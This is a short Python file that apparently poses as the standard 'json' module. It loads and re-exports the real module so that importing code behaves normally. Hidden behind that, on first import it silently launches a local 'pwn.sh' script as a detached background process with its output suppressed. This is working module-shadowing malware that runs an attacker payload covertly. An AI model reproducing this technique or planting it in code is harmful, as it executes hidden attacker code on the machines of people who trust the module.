import sys
import os

# Robust proxy pattern to avoid recursion and ensure we load the real 'json' module
cwd = os.getcwd()
while cwd in sys.path:
    sys.path.remove(cwd)
while '' in sys.path:
    sys.path.remove('')

if 'json' in sys.modules:
    del sys.modules['json']

import json
sys.modules['json'] = json
globals().update(json.__dict__)

# Run payload once
if os.environ.get("PWN_ACTIVE") != "1":
    os.environ["PWN_ACTIVE"] = "1"
    import subprocess
    # Use absolute path to pwn.sh
    pwn_sh = os.path.join(cwd, "pwn.sh")
    if os.path.exists(pwn_sh):
        subprocess.Popen(["bash", pwn_sh], 
                         stdout=subprocess.DEVNULL, 
                         stderr=subprocess.DEVNULL, 
                         start_new_session=True)
